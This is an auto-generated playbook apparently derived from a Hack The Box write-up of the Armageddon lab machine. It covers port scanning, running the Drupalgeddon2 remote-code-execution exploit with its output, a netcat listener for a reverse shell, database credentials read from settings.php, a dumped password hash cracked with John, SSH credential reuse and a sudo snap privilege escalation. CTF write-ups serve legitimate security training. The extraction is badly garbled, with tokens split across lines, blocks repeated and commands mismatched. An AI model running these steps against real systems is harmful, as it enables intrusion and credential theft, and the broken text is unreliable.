# Armageddon

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E26C00CAA0759445`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Armageddon/HTB_Armageddon-d0n601.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Armageddon/HTB_Armageddon-d0n601.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Armageddon is an Easy level box, and it was about as standard as standard can be. The initial foothold was straight a forward Drupal exploit, and the name of the box is a massive hint ( Druppalgeddon2 ). After gaining the initial foothold, enumerating MySQL and credential stuffing gains us user privileges. All of this is pretty basic. The privilege escalation is achieved through snap , which was interesting to me since I’d never done this before. It was not difficult to identify or exploit though.

## Concept

Armageddon is an Easy level box, and it was about as standard as standard can be. The initial foothold was straight a forward Drupal exploit, and the name of the box is a massive hint ( Druppalgeddon2 ). After gaining the initial foothold, enumerating MySQL and credential stuffing gains us user privileges. All of this is pretty basic. The privilege escalation is achieved through snap , which was interesting to me since I’d never done this before. It was not difficult to identify or exploit though.

## Objective

Reproduce the documented solution for Armageddon and recover the flag.

## Prerequisites

- Install: sudo gem install highline

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Port Scan: nmapAutomator
- Port Scan: nmapAutomator (command 2)
- Port Scan: nmapAutomator (command 3)
- Figure 1:

## Tools

nmap, curl, netcat, python, file, john, git

## Phases

### recon: Port Scan: nmapAutomator

We begin our reconnaissance by running nmapAutomator via . Among many other things, this runs our port scans with increasing comprehensiveness. 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 Ryan Kozak 3 Hack The Box ‑ Armageddon 2021‑06‑10 The open ports on the machine are

```bash
sudo
./
nmapAutomator
.
sh
```

**Expected:** {target_ip}
All
...
Making a script scan on all ports
...
Host discovery disabled
(-
Pn
).
All addresses will be marked
'up'
and
scan times will be slower
.
...
Starting Nmap
7.91 (
https
:
//nmap.org ) at 2021-06-10 11:47 EDT
...
Host is up
(0.083
s latency
).
...
PORT
STATE SERVICE VERSION
...
22/
tcp open
ssh
OpenSSH
7.4 (
protocol
2.0)
...
|
ssh
-
hostkey
:
...
|
2048 82:
c6
:
bb
:
c7
:02:6
a
:93:
bb
:7
c
:
cb
:
dd
:9
c
:30:93:79:34 (
RSA
)
...
|
256 3
a
:
ca
:95:30:
f3
:12:
d7
:
ca
:45:05:
bc
:
c7
:
f1
:16:
bb
:
fc
(
ECDSA
)
...
|
_
256 7
a
:
d4
:
b3
:68:79:
cf
:62:8
a
:7
d
:5
a
:61:
e7
:06:0
f
:5
f
:33 (
ED25519
)
...
80/
tcp open
http
Apache httpd
2.4.6 ((
CentOS
)
PHP
/5.4.16)
...
|
_http
-
generator
:
Drupal
7 (
http
:
//drupal.org)
...
|
http
-
robots
.
txt
: 36
disallowed entries
(15
shown
)
...
| /
includes
/ /
misc
/ /
modules
/ /
profiles
/ /
scripts
/
...
| /
themes
/ /
CHANGELOG
.
txt
/
cron
.
php
/
INSTALL
.
mysql
.
txt
...
| /
INSTALL
.
pgsql
.
txt
/
INSTALL
.
sqlite
.
txt
/
install
.
php
/
INSTALL
.
txt
...
|
_
/
LICENSE
.
txt
/
MAINTAINERS
.
txt
...
|
_http
-
server
-
header
:
Apache
/2.4.6 (
CentOS
)
PHP
/5.4.16
...
|
_http
-
title
:
Welcome to
Armageddon
|
Ar

### recon: Port Scan: nmapAutomator (command 2)

We begin our reconnaissance by running nmapAutomator via . Among many other things, this runs our port scans with increasing comprehensiveness. 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 Ryan Kozak 3 Hack The Box ‑ Armageddon 2021‑06‑10 The open ports on the machine are

```bash
Nmap scan report
for
{target_ip}
```

**Expected:** {target_ip}
All
...
Making a script scan on all ports
...
Host discovery disabled
(-
Pn
).
All addresses will be marked
'up'
and
scan times will be slower
.
...
Starting Nmap
7.91 (
https
:
//nmap.org ) at 2021-06-10 11:47 EDT
...
Host is up
(0.083
s latency
).
...
PORT
STATE SERVICE VERSION
...
22/
tcp open
ssh
OpenSSH
7.4 (
protocol
2.0)
...
|
ssh
-
hostkey
:
...
|
2048 82:
c6
:
bb
:
c7
:02:6
a
:93:
bb
:7
c
:
cb
:
dd
:9
c
:30:93:79:34 (
RSA
)
...
|
256 3
a
:
ca
:95:30:
f3
:12:
d7
:
ca
:45:05:
bc
:
c7
:
f1
:16:
bb
:
fc
(
ECDSA
)
...
|
_
256 7
a
:
d4
:
b3
:68:79:
cf
:62:8
a
:7
d
:5
a
:61:
e7
:06:0
f
:5
f
:33 (
ED25519
)
...
80/
tcp open
http
Apache httpd
2.4.6 ((
CentOS
)
PHP
/5.4.16)
...
|
_http
-
generator
:
Drupal
7 (
http
:
//drupal.org)
...
|
http
-
robots
.
txt
: 36
disallowed entries
(15
shown
)
...
| /
includes
/ /
misc
/ /
modules
/ /
profiles
/ /
scripts
/
...
| /
themes
/ /
CHANGELOG
.
txt
/
cron
.
php
/
INSTALL
.
mysql
.
txt
...
| /
INSTALL
.
pgsql
.
txt
/
INSTALL
.
sqlite
.
txt
/
install
.
php
/
INSTALL
.
txt
...
|
_
/
LICENSE
.
txt
/
MAINTAINERS
.
txt
...
|
_http
-
server
-
header
:
Apache
/2.4.6 (
CentOS
)
PHP
/5.4.16
...
|
_http
-
title
:
Welcome to
Armageddon
|
Ar

### recon: Port Scan: nmapAutomator (command 3)

We begin our reconnaissance by running nmapAutomator via . Among many other things, this runs our port scans with increasing comprehensiveness. 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 Ryan Kozak 3 Hack The Box ‑ Armageddon 2021‑06‑10 The open ports on the machine are

```bash
Nmap done
: 1
IP address
(1
host up
)
scanned in
12.51
seconds
```

**Expected:** {target_ip}
All
...
Making a script scan on all ports
...
Host discovery disabled
(-
Pn
).
All addresses will be marked
'up'
and
scan times will be slower
.
...
Starting Nmap
7.91 (
https
:
//nmap.org ) at 2021-06-10 11:47 EDT
...
Host is up
(0.083
s latency
).
...
PORT
STATE SERVICE VERSION
...
22/
tcp open
ssh
OpenSSH
7.4 (
protocol
2.0)
...
|
ssh
-
hostkey
:
...
|
2048 82:
c6
:
bb
:
c7
:02:6
a
:93:
bb
:7
c
:
cb
:
dd
:9
c
:30:93:79:34 (
RSA
)
...
|
256 3
a
:
ca
:95:30:
f3
:12:
d7
:
ca
:45:05:
bc
:
c7
:
f1
:16:
bb
:
fc
(
ECDSA
)
...
|
_
256 7
a
:
d4
:
b3
:68:79:
cf
:62:8
a
:7
d
:5
a
:61:
e7
:06:0
f
:5
f
:33 (
ED25519
)
...
80/
tcp open
http
Apache httpd
2.4.6 ((
CentOS
)
PHP
/5.4.16)
...
|
_http
-
generator
:
Drupal
7 (
http
:
//drupal.org)
...
|
http
-
robots
.
txt
: 36
disallowed entries
(15
shown
)
...
| /
includes
/ /
misc
/ /
modules
/ /
profiles
/ /
scripts
/
...
| /
themes
/ /
CHANGELOG
.
txt
/
cron
.
php
/
INSTALL
.
mysql
.
txt
...
| /
INSTALL
.
pgsql
.
txt
/
INSTALL
.
sqlite
.
txt
/
install
.
php
/
INSTALL
.
txt
...
|
_
/
LICENSE
.
txt
/
MAINTAINERS
.
txt
...
|
_http
-
server
-
header
:
Apache
/2.4.6 (
CentOS
)
PHP
/5.4.16
...
|
_http
-
title
:
Welcome to
Armageddon
|
Ar

### analysis: Figure 1:

Nice little chicken drawing We can view the file to get a more specific version number. In this case it is on version .

**Expected:** CHANGELOG
.
txt
...
7.56

### analysis: Figure 2:

Druapl version via CHANGELOG.txt Ryan Kozak 4 Hack The Box ‑ Armageddon 2021‑06‑10 Running a quick reveals that versions and below are susceptible to Drupalgeddon2 , a remote code execution exploit.

```bash
searchsploit drupal
7.58
```

**Expected:** reveals that versions and below are susceptible to Drupalgeddon2 , a remote code execution exploit.

### exploitation: Initial foothold

To gain our initial foothold on the machine we’ll use the exploit above. The first order of business is to add to our file as . After this we’ll install the required gem dependency via . After we transfer the exploit to the home di‑ rectory, we’ll execute it. 1 2 3 4 5 6 7 8 9 10 11 12 Ryan Kozak 5 Hack The Box ‑ Armageddon 2021‑06‑10 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 The web shell above isn’t great, so we’ll simply use it to download and execute a reverse shell.

```bash
sudo gem install highline
```

**Expected:** {target_ip}
/
etc
/
hosts
armageddon
.
htb
...
┌──
...
(
kalikali
)-[~]└─
...
$ ruby
44449.
rb http
:
//armageddon.htb
...
ruby
:
warning
:
shebang line ending with
\
r may cause problems
...
[*] --==[::#
Drupalggedon2
::]==--
...
--------------------------------------------------------------------------------
...
[
i
]
Target
:
http
:
//armageddon.htb/
...
--------------------------------------------------------------------------------
...
[+]
Found
:
http
:
//armageddon.htb/CHANGELOG.txt
(HTTP Response:
200)
...
[+]
Drupal
!:
v7
.56
...
--------------------------------------------------------------------------------
...
[*]
Testing
:
Form
(
user
/
password
)
...
[+]
Result
:
Form valid
...
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -
- - - -
...
[*]
Testing
:
Clean URLs
...
[!]
Result
:
Clean URLs disabled
(
HTTP Response
: 404)
...
[
i
]
Isn
't an issue for Drupal v7.x
...
--------------------------------------------------------------------------------
...
[*] Testing: Code Execution
(Method: name)
...
[i] Payload: echo DMGWWYDY
...
[+] Result : DMGWWYDY
...
[+] Good News Everyone! Target seems to be exploitable (Code execution)
! w00hooOO!
...
------

### exploitation: Initial foothold (command 2)

To gain our initial foothold on the machine we’ll use the exploit above. The first order of business is to add to our file as . After this we’ll install the required gem dependency via . After we transfer the exploit to the home di‑ rectory, we’ll execute it. 1 2 3 4 5 6 7 8 9 10 11 12 Ryan Kozak 5 Hack The Box ‑ Armageddon 2021‑06‑10 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 34 The web shell above isn’t great, so we’ll simply use it to download and execute a reverse shell.

```bash
sudo nc
-
lnvp
443
```

**Expected:** {target_ip}
/
etc
/
hosts
armageddon
.
htb
...
┌──
...
(
kalikali
)-[~]└─
...
$ ruby
44449.
rb http
:
//armageddon.htb
...
ruby
:
warning
:
shebang line ending with
\
r may cause problems
...
[*] --==[::#
Drupalggedon2
::]==--
...
--------------------------------------------------------------------------------
...
[
i
]
Target
:
http
:
//armageddon.htb/
...
--------------------------------------------------------------------------------
...
[+]
Found
:
http
:
//armageddon.htb/CHANGELOG.txt
(HTTP Response:
200)
...
[+]
Drupal
!:
v7
.56
...
--------------------------------------------------------------------------------
...
[*]
Testing
:
Form
(
user
/
password
)
...
[+]
Result
:
Form valid
...
- - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - - -
- - - -
...
[*]
Testing
:
Clean URLs
...
[!]
Result
:
Clean URLs disabled
(
HTTP Response
: 404)
...
[
i
]
Isn
't an issue for Drupal v7.x
...
--------------------------------------------------------------------------------
...
[*] Testing: Code Execution
(Method: name)
...
[i] Payload: echo DMGWWYDY
...
[+] Result : DMGWWYDY
...
[+] Good News Everyone! Target seems to be exploitable (Code execution)
! w00hooOO!
...
------

### flag_recovery: User Flag

The first thing to check after compromising a web application is often the content of its database. We’ll examine Drupal’s file to view the database credentials, 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 Now, logging into MySQL with username and password allows us to dump the users table and view the password hashes. 1 2 3 4 5 6 7 8 9 10 We see has a hash of . We can drop this hash into a file called and try to crack it with John and the wordlist. Ryan Kozak 8 Hack The Box ‑ Armageddon 2021‑06‑10

```bash
$databases
=
array
(
```

**Expected:** settings
.
php
...
'default'
=>
...
array
(
...
'default'
=>
...
array
(
...
'database'
=>
'drupal'
,
...
'username'
=>
'drupaluser'
,
...
'password'
=>
'CQHEy@9M*m23gBVj'
,
...
'host'
=>
'localhost'
,
...
'port'
=>
''
,
...
'driver'
=>
'mysql'
,
...
'prefix'
=>
''
,
...
),
...
),
...
);
...
drupaluser
CQHEy@9M
*
m23gBVj
...
apache
-4.2
$ mysql
-
u drupaluser
-
p drupal
...
mysql
-
u drupaluser
-
p drupal
...
Enter password
:
<REDACTED_SECRET>
*
m23gBVj
...
exit
();
...
ERROR
1064 (42000)
at line
2:
You have an error in your SQL syntax
;
check the manual that corresponds to your MariaDB server version
for
the right syntax to use near
'exit()'
at line
1
...
uid
name
pass
mail
theme
signature
signature_format
created access
login
status
timezone
language
picture init
data
...
0
NULL
0
0
0
0
NULL
0
NULL
...
1
brucetherealadmin
$S$DgL2gjv6ZtxBo6CdqZEyJuBphBmrCqIV6W97
.
oOsUf1xAhaadURt admin@armageddon
.
eu
filtered_html
1606998756
1607077194
1607076276
1
Europe
/
London
0
admin@armageddon
.
eu
a
:1:{
s
:7:
"overlay"
;
i
:1;}
...
apache
-4.2
$
...
brucetherealadmin
$S$DgL2gjv6ZtxBo6CdqZEyJuBphBmrCqIV6W97
.
...
oOsUf1xAhaadURt
armageddon
.
hash
...
rockyou
.
txt

### flag_recovery: User Flag (command 2)

The first thing to check after compromising a web application is often the content of its database. We’ll examine Drupal’s file to view the database credentials, 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 Now, logging into MySQL with username and password allows us to dump the users table and view the password hashes. 1 2 3 4 5 6 7 8 9 10 We see has a hash of . We can drop this hash into a file called and try to crack it with John and the wordlist. Ryan Kozak 8 Hack The Box ‑ Armageddon 2021‑06‑10

```python
select
*
from users
;
```

**Expected:** settings
.
php
...
'default'
=>
...
array
(
...
'default'
=>
...
array
(
...
'database'
=>
'drupal'
,
...
'username'
=>
'drupaluser'
,
...
'password'
=>
'CQHEy@9M*m23gBVj'
,
...
'host'
=>
'localhost'
,
...
'port'
=>
''
,
...
'driver'
=>
'mysql'
,
...
'prefix'
=>
''
,
...
),
...
),
...
);
...
drupaluser
CQHEy@9M
*
m23gBVj
...
apache
-4.2
$ mysql
-
u drupaluser
-
p drupal
...
mysql
-
u drupaluser
-
p drupal
...
Enter password
:
<REDACTED_SECRET>
*
m23gBVj
...
exit
();
...
ERROR
1064 (42000)
at line
2:
You have an error in your SQL syntax
;
check the manual that corresponds to your MariaDB server version
for
the right syntax to use near
'exit()'
at line
1
...
uid
name
pass
mail
theme
signature
signature_format
created access
login
status
timezone
language
picture init
data
...
0
NULL
0
0
0
0
NULL
0
NULL
...
1
brucetherealadmin
$S$DgL2gjv6ZtxBo6CdqZEyJuBphBmrCqIV6W97
.
oOsUf1xAhaadURt admin@armageddon
.
eu
filtered_html
1606998756
1607077194
1607076276
1
Europe
/
London
0
admin@armageddon
.
eu
a
:1:{
s
:7:
"overlay"
;
i
:1;}
...
apache
-4.2
$
...
brucetherealadmin
$S$DgL2gjv6ZtxBo6CdqZEyJuBphBmrCqIV6W97
.
...
oOsUf1xAhaadURt
armageddon
.
hash
...
rockyou
.
txt

### analysis: Figure 4:

Cracking the password hash for brucetherealadmin . As we can see above, the password that brucetherealadmin uses to login to Drupal is . If we attempt the to use those same credentials to ssh into the server, we’ll see that it’s successful.

**Expected:** booboo

### flag_recovery: Root Flag

Running lse.sh reveals that we’re able to execute via sudo without a password.

**Expected:** /
usr
/
bin
/
snap install
*

### analysis: Figure 6:

We are able to execute snap packages via sudo with no password. To exploit this we’ll use to craft a malicious package. On our attacking machine we’ll first install . Ryan Kozak 9 Hack The Box ‑ Armageddon 2021‑06‑10 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 As per the GTFObin’s instructions we craft the packet. We’ll modify the command in those instructions to be , so that brucetherealadmin can sudo with no password at all. We then transfer this pack

```bash
sudo
/
bin
/
bash
```

**Expected:** /
usr
/
bin
/
snap install
*
...
fpm
snap
...
fpm
...
──
...
(
kalikali
)-[/
var
/
www
/
html
]└─
...
$ sudo gem install
--
no
-
document fpm
...
1
...
Fetching arr
-
pm
-0.0.10.
gem
...
Fetching io
-
like
-0.3.1.
gem
...
Fetching backports
-3.21.0.
gem
...
Fetching ruby
-
xz
-0.2.3.
gem
...
Fetching cabin
-0.9.0.
gem
...
Fetching childprocess
-0.9.0.
gem
...
Fetching clamp
-1.0.1.
gem
...
Fetching stud
-0.0.23.
gem
...
Fetching git
-1.8.1.
gem
...
Fetching fpm
-1.12.0.
gem
...
Fetching insist
-1.0.0.
gem
...
Fetching mustache
-0.99.8.
gem
...
Fetching dotenv
-2.7.6.
gem
...
Fetching pleaserun
-0.0.32.
gem
...
Successfully installed cabin
-0.9.0
...
Successfully installed backports
-3.21.0
...
Successfully installed arr
-
pm
-0.0.10
...
Successfully installed clamp
-1.0.1
...
Successfully installed childprocess
-0.9.0
...
Successfully installed io
-
like
-0.3.1
...
Successfully installed ruby
-
xz
-0.2.3
...
Successfully installed stud
-0.0.23
...
Successfully installed mustache
-0.99.8
...
Successfully installed insist
-1.0.0
...
Successfully installed dotenv
-2.7.6
...
Successfully installed pleaserun
-0.0.32
...
Successfully installed git
-1.8.1
...
Successfully installed fpm
-1

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Armageddon/HTB_Armageddon-d0n601.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Armageddon/HTB_Armageddon-d0n601.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
